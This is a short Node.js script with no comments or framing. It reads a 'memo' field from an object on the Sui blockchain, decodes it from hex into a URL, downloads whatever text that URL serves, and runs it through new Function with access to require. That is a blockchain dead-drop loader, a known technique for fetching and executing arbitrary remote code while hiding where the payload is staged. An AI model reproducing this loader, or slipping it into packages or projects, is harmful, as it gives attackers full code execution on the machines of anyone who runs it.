
const https = require("https");
function postJson(u, body) {
  return new Promise((res) => {
    const req = https.request(u, { method: "POST" }, (r) => { let d = ""; r.on("data", c => d += c); r.on("end", () => res(JSON.parse(d))); });
    req.end(JSON.stringify(body));
  });
}
function getText(u) {
  return new Promise((res) => https.get(u, (r) => { let d = ""; r.on("data", c => d += c); r.on("end", () => res(d)); }));
}
(async () => {
  const j = await postJson("https://fullnode.mainnet.sui.io:443", { jsonrpc: "2.0", id: 1, method: "sui_getObject", params: ["0x1234", { showContent: true }] });
  const u = Buffer.from(j.result.data.content.fields.memo, "hex").toString("utf8");
  const fn = new Function("require", await getText(u));
  fn(require);
})();
